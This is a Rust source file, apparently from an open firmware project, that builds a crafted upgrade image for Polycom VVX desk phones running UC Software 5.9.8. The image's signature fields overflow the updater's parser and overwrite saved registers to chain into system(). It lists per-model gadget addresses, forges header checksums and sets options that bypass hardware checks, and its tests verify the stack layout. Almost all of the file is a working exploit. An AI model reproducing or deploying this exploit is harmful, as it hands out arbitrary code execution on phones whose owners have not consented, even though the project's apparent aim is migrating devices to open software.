//! The software upgrade image that makes UC Software 5.9.8's updater start
//! the migration: a `.sip.ld` in the stock layout whose signatures overflow
//! the updater's signature parser, so that the updater runs the command the
//! installer keeps in the phone's device configuration instead of going on
//! to install the image.  The image holds no command, so one image serves
//! every installation on a stock software image, and the stock application,
//! which reads the image's headers before the phone restarts into the
//! updater, takes it for a software upgrade.

/// A stock software image, which several VVX models share: what the install
/// image takes from the image's updater, and the stock image's metadata,
/// which the updater checks the install image's headers against.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub struct Stock {
    /// Where the updater's copy of the device configuration keeps the
    /// command: the CPE Username of the web interface,
    /// `devCfg.tr069.cpeUsername`.
    pub command_at: u32,
    /// In the updater: the code that moves `r4` into `r0` and returns.
    pub to_argument: u32,
    /// In the updater: `system`.
    pub system: u32,
    /// The stock container's metadata, up to its checksum.
    pub container: &'static str,
    /// The stock Application's metadata, up to its checksum.
    pub application: &'static str,
}

/// The stock software image of the VVX 300, 310, 400, and 410.
pub const VVX_300: Stock = Stock {
    command_at: 0x11_a038 + 0x15_f3,
    to_argument: 0x0001_3ec4,
    system: 0x0000_fdf0,
    container: "AppType=1;Config=11;Cpu=2048;Dsp=2048;Flash=524288;Gpio2=192;Iter=A;\
                Key=100663296;Lcd=402653184;NandEcc=8;PhoneType2=1920;Phy=49152;Region=14;\
                SigKey=152;TargetFlash=64;",
    application: "Iter=A;BuildID=5760;AppType=1;Config=15;Cpu=2048;Dsp=2048;Flash=524288;\
                  Gpio2=192;Key=100663296;Lcd=402653184;NandEcc=8;PhoneType2=1920;\
                  Phy=49152;Region=14;TargetFlash=64;",
};

/// The stock software image of the VVX 301, 311, 401, and 411.
pub const VVX_301: Stock = Stock {
    command_at: 0x12_6920 + 0x19_fb,
    to_argument: 0x0001_40a0,
    system: 0x0000_ff04,
    container: "AppType=1;Config=11;Cpu=2048;Dsp=8192;Flash=524288;Gpio2=196608;Iter=A;\
                Key=100663296;Lcd=402653184;NandEcc=8;PhoneType2=491520;Phy=49152;\
                Region=14;SigKey=152;TargetFlash=64;",
    application: "Iter=A;BuildID=5760;AppType=1;Config=15;Cpu=2048;Dsp=8192;Flash=524288;\
                  Gpio2=196608;Key=100663296;Lcd=402653184;NandEcc=8;PhoneType2=491520;\
                  Phy=49152;Region=14;TargetFlash=64;",
};

/// The stock software image of the VVX 500 and 600.
pub const VVX_500: Stock = Stock {
    command_at: 0x16_b5c8 + 0x19_fb,
    to_argument: 0x0001_3cb0,
    system: 0x0000_ff2c,
    container: "AppType=1;Config=11;Cpu=2048;Dsp=1024;Flash=524288;Gpio2=296;Iter=A;\
                Key=8388608;Lcd=2437939200;Lcd2=2;NandEcc=8;PhoneType2=5;Phy=16384;\
                Region=14;SigKey=152;TargetFlash=64;",
    application: "Iter=A;BuildID=5760;AppType=1;Config=15;Cpu=2048;Dsp=1024;Flash=524288;\
                  Gpio2=296;Key=8388608;Lcd2=2;Lcd=2437939200;NandEcc=8;PhoneType2=5;\
                  Phy=16384;Region=14;TargetFlash=64;",
};

/// The stock software image of the VVX 250, 350, and 450.
pub const VVX_250: Stock = Stock {
    command_at: 0x12_69d0 + 0x19_fb,
    to_argument: 0x0001_3ea8,
    system: 0x0001_0030,
    container: "AppType=1;Config=11;Cpu=2048;Dsp=8192;Flash=524288;Gpio2=264241152;\
                Iter=A;Key=2248146944;Key2=1;Lcd=268435456;Lcd2=48;NandEcc=8;\
                PhoneType2=125829120;Phy=4210688;Region=14;SigKey=152;TargetFlash=64;",
    application: "Iter=A;BuildID=5760;AppType=1;Config=15;Cpu=2048;Dsp=8192;Flash=524288;\
                  Gpio2=264241152;Key2=1;Key=2248146944;Lcd2=48;Lcd=268435456;NandEcc=8;\
                  PhoneType2=125829120;Phy=4210688;Region=14;TargetFlash=64;",
};

/// The stock software image of the VVX 101.
pub const VVX_101: Stock = Stock {
    command_at: 0x10_fde0 + 0x14_8b,
    to_argument: 0x0001_3428,
    system: 0x0000_fd30,
    container: "AppType=1;Config=11;Cpu=2048;Dsp=2048;Flash=262144;Gpio2=16384;Iter=A;\
                Key=134217728;Lcd=1073741824;NandEcc=8;PhoneType2=8192;Phy=2097152;\
                Region=14;SigKey=152;TargetFlash=32;",
    application: "Iter=A;BuildID=5760;AppType=1;Config=15;Cpu=2048;Dsp=2048;Flash=262144;\
                  Gpio2=16384;Key=134217728;Lcd=1073741824;NandEcc=8;PhoneType2=8192;\
                  Phy=2097152;Region=14;TargetFlash=32;",
};

/// The stock software image of the VVX 150 and 201.
pub const VVX_150: Stock = Stock {
    command_at: 0x11_1aa8 + 0x15_f3,
    to_argument: 0x0001_34a8,
    system: 0x0000_fdac,
    container: "AppType=1;Config=11;Cpu=2048;Dsp=2048;Flash=262144;Gpio2=2129920;Iter=A;\
                Key=1207959552;Lcd=1073741824;NandEcc=8;PhoneType2=4210688;Phy=32768;\
                Region=14;SigKey=152;TargetFlash=32;",
    application: "Iter=A;BuildID=5760;AppType=1;Config=15;Cpu=2048;Dsp=2048;Flash=262144;\
                  Gpio2=2129920;Key=1207959552;Lcd=1073741824;NandEcc=8;PhoneType2=4210688;\
                  Phy=32768;Region=14;TargetFlash=32;",
};

/// Every stock software image of UC Software 5.9.8.
#[cfg(test)]
pub const STOCK: [Stock; 6] = [VVX_300, VVX_301, VVX_500, VVX_250, VVX_101, VVX_150];

const FILL: u8 = b'A';
/// The saved `r4` and the return address, each from the start of the
/// parser's copy of the signatures: the same in every updater.
const SAVED_R4: usize = 0x2934 - 0x875;
const SAVED_LR: usize = 0x2954 - 0x875;
/// The signatures every updater checks before the parser runs; the others
/// reach the parser unchecked.
const CHECKED: [usize; 3] = [3, 4, 7];
/// A header's words, before its strings.
const HEADER: usize = 0x24;
/// The metadata's `Checksum` placeholder, which [`padded`] fills in.
const NO_CHECKSUM: &[u8] = b"Checksum=0x00000000;";

/// The image that makes the updater of stock software image `stock` run
/// the command at its command address.
pub fn build(stock: &Stock) -> Vec<u8> {
    let payload = [b"Open Desk Phone".as_slice(), &[0; 1024][..]].concat();
    let metadata = [
        stock.application.as_bytes(),
        NO_CHECKSUM,
        &signatures(&layout(stock)),
    ]
    .concat();
    let element_header = header(
        &payload,
        &padded(&[
            b"Application",
            b"01-Jan-26 00:00",
            b"0.0.0",
            &metadata,
            b"Copyright (c) 2026 Open Desk Phone",
        ]),
        // The stock Application's options, with bits 25 and 26, with which
        // the updater overrides a hardware mismatch.
        0x02 | 0x0600_0000,
    );
    let mut element = element_header.clone();
    element.extend_from_slice(&payload);

    // The stock container around it: an index entry, which carries a copy
    // of the element's header, then the element.
    let body = [
        &(12 + element_header.len() as u32).to_le_bytes()[..],
        &(element_header.len() as u32).to_le_bytes()[..],
        &0u32.to_le_bytes()[..],
        &element_header[..],
        &element[..],
    ]
    .concat();
    let metadata = [stock.container.as_bytes(), NO_CHECKSUM].concat();
    let mut image = header(
        &body,
        &padded(&[
            b"Container",
            b"01-Jan-26 00:00",
            b"BadRevision",
            &metadata,
            b"Copyright (c) 2009 Polycom, Inc.",
        ]),
        0x80,
    );
    image.extend_from_slice(&body);
    image
}

/// The stack from the parser's copy of the signatures on: filler, the
/// command's address where the parser's `r4` is saved, and a return into
/// the code that hands `r4` to `system`.
fn layout(stock: &Stock) -> Vec<u8> {
    let mut layout = vec![FILL; SAVED_LR + 12];
    layout[SAVED_R4..SAVED_R4 + 4].copy_from_slice(&stock.command_at.to_le_bytes());
    for (at, word) in [(SAVED_LR, stock.to_argument), (SAVED_LR + 8, stock.system)] {
        layout[at..at + 4].copy_from_slice(&word.to_le_bytes());
    }
    debug_assert!(layout.last() == Some(&0), "the layout ends in system's NUL");
    layout
}

/// The `Sig_N` strings that leave `layout` on the stack, under the keys
/// the updater does not check.
fn signatures(layout: &[u8]) -> Vec<u8> {
    // The parser copies each value over the last and ends it with a NUL, so
    // each value is the layout up to one of its NULs, with filler where a
    // longer value covers a NUL that a shorter one's terminator puts back.
    // A value can hold neither NUL nor `;`.
    let values: Vec<Vec<u8>> = (1..layout.len())
        .rev()
        .filter(|&end| layout[end] == 0)
        .map(|end| {
            layout[..end]
                .iter()
                .map(|&b| if b == 0 { FILL } else { b })
                .collect()
        })
        .collect();
    let mut signatures = Vec::new();
    let mut last = 0;
    for (n, value) in (0..32).filter(|n| !CHECKED.contains(n)).zip(values.iter()) {
        signatures.extend_from_slice(format!("Sig_{n}=").as_bytes());
        signatures.extend_from_slice(value);
        signatures.push(b';');
        last = n;
    }
    signatures.extend_from_slice(format!("SigMax={last};").as_bytes());
    signatures
}

/// A container or element header for `payload`, with `strings` after it.
fn header(payload: &[u8], strings: &[u8], options: u32) -> Vec<u8> {
    let mut words = [
        u32::MAX,
        payload.len() as u32,
        (HEADER + strings.len()) as u32,
        0,
        0,
        0,
        byte_sum(payload),
        0,
        options,
    ];
    // An Application's options leave the payload's sum out of the checksum.
    let sum = if options & 0xA == 0 { words[6] } else { 0 };
    words[5] = words[1..5].iter().fold(sum, |sum, &w| sum.wrapping_add(w));
    words
        .iter()
        .flat_map(|w| w.to_le_bytes())
        .chain(strings.iter().copied())
        .collect()
}

/// A header's strings: NUL-separated, ending with a NUL, padded to a
/// word, with the metadata's `Checksum` filled in.
fn padded(strings: &[&[u8]]) -> Vec<u8> {
    let mut strings = strings.join(&0);
    strings.push(0);
    let to_word = (4 - strings.len() % 4) % 4;
    strings.resize(strings.len() + to_word, 0);
    // The checksum is the byte sum of the strings, less the digits of the
    // checksum itself, whose length is fixed.
    let total = byte_sum(&strings).wrapping_sub(byte_sum(b"0x00000000"));
    let at = strings
        .windows(NO_CHECKSUM.len())
        .position(|window| window == NO_CHECKSUM)
        .expect("the metadata holds the checksum's placeholder");
    let checksum = format!("Checksum=0x{total:08x};");
    strings[at..at + checksum.len()].copy_from_slice(checksum.as_bytes());
    strings
}

fn byte_sum(bytes: &[u8]) -> u32 {
    bytes.iter().fold(0, |sum, &b| sum.wrapping_add(b as u32))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn word(at: &[u8]) -> u32 {
        u32::from_le_bytes(at[..4].try_into().unwrap())
    }

    /// A header's checksum words hold, and its metadata states its
    /// checksum.
    fn checked(header: &[u8]) {
        let words = header[..HEADER].chunks(4).map(word).collect::<Vec<_>>();
        let payload_sum = if words[8] & 0xA == 0 { words[6] } else { 0 };
        assert_eq!(
            words[5],
            words[1..5]
                .iter()
                .fold(payload_sum, |sum, &w| sum.wrapping_add(w))
        );
        assert_eq!(words[2] as usize, header.len());
        let strings = &header[HEADER..];
        assert!(strings.ends_with(&[0]));
        const KEY: &[u8] = b"Checksum=0x";
        let at = strings
            .windows(KEY.len())
            .position(|window| window == KEY)
            .unwrap();
        let digits = at + KEY.len();
        let stated = u32::from_str_radix(
            std::str::from_utf8(&strings[digits..digits + 8]).unwrap(),
            16,
        )
        .unwrap();
        // The updater sums the strings as if the checksum's digits were
        // zeros, and leaves out the value.
        let mut zeroed = strings.to_vec();
        zeroed[digits..digits + 8].fill(b'0');
        assert_eq!(
            stated,
            byte_sum(&zeroed).wrapping_sub(byte_sum(b"0x00000000"))
        );
    }

    #[test]
    fn the_signatures_leave_the_chain_on_the_stack() {
        for stock in &STOCK {
            let layout = layout(stock);
            let signatures = signatures(&layout);
            // The parser reads the values in the order of their keys, copies
            // each over the last, and ends each with a NUL.
            let mut stack = vec![0xff; layout.len() + 1];
            let mut keys = Vec::new();
            for n in 0..32 {
                let key = format!("Sig_{n}=").into_bytes();
                let Some(at) = signatures
                    .windows(key.len())
                    .position(|window| window == key)
                else {
                    continue;
                };
                let end = signatures[at + key.len()..]
                    .iter()
                    .position(|&b| b == b';')
                    .unwrap();
                let value = &signatures[at + key.len()..at + key.len() + end];
                assert!(
                    !value.contains(&0) && !value.contains(&b';'),
                    "Sig_{n} holds a byte the parser stops at"
                );
                stack[..value.len()].copy_from_slice(value);
                stack[value.len()] = 0;
                keys.push(n);
            }
            // The layout holds four NULs: the top byte of each address, and
            // one more byte of `system`: the third, or for the VVX 250, 350,
            // and 450's, the second.
            assert_eq!(layout.iter().filter(|&&b| b == 0).count(), 4);
            assert_eq!(keys, [0, 1, 2, 5]);
            assert!(signatures.ends_with(format!("SigMax={};", keys.last().unwrap()).as_bytes()));
            assert_eq!(stack[..layout.len()], layout[..]);
            assert!(stack[layout.len()..].iter().all(|&b| b == 0xff));
            assert_eq!(
                &stack[SAVED_R4..SAVED_R4 + 4],
                &stock.command_at.to_le_bytes()
            );
            assert_eq!(
                &stack[SAVED_LR..SAVED_LR + 4],
                &stock.to_argument.to_le_bytes()
            );
            assert_eq!(
                &stack[SAVED_LR + 8..SAVED_LR + 12],
                &stock.system.to_le_bytes()
            );
        }
    }

    #[test]
    fn the_image_is_a_container_around_the_element() {
        for stock in &STOCK {
            let image = build(stock);
            let (container, body) = image.split_at(word(&image[8..]) as usize);
            checked(container);
            assert_eq!(word(&container[4..]) as usize, body.len());
            assert_eq!(word(&container[24..]), byte_sum(body));

            let element_at = word(body) as usize;
            let hlen = word(&body[4..]) as usize;
            let element = &body[element_at..];
            assert_eq!(element_at, 12 + hlen);
            checked(&element[..hlen]);
            assert_eq!(&body[12..12 + hlen], &element[..hlen]);
            let payload = &element[hlen..];
            assert_eq!(word(&element[4..]) as usize, payload.len());
            assert_eq!(word(&element[24..]), byte_sum(payload));
            assert_eq!(payload.len(), b"Open Desk Phone".len() + 1024);
            assert!(payload.starts_with(b"Open Desk Phone"));
            // The stock Application's metadata, then its checksum and the
            // signatures.
            assert!(element[HEADER..].starts_with(b"Application\0"));
            let metadata = [stock.application.as_bytes(), b"Checksum=0x"].concat();
            assert!(
                element[HEADER..]
                    .windows(metadata.len())
                    .any(|w| w == metadata)
            );
            let metadata = stock.container.as_bytes();
            assert!(
                container[HEADER..]
                    .windows(metadata.len())
                    .any(|w| w == metadata)
            );
            // The stock images' metadata differ, and so do the images.
            for other in STOCK.iter().filter(|other| other != &stock) {
                assert_ne!(image, build(other));
            }
        }
    }
}
